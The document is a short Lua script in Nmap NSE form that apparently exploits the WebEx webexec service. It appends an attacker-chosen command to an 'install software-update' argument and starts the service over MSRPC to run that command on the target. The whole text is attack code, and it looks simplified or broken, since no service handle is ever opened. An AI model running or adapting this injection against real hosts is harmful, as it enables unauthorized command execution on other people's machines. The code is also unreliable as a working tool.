local stdnse = require "stdnse"
local msrpc = require "msrpc"
portrule = function() return true end
action = function(handle)
  local command = stdnse.get_script_args("webexec_command")
  local args = 'install software-update 1 ' .. command
  msrpc.svcctl_startservicew(handle, args)
end
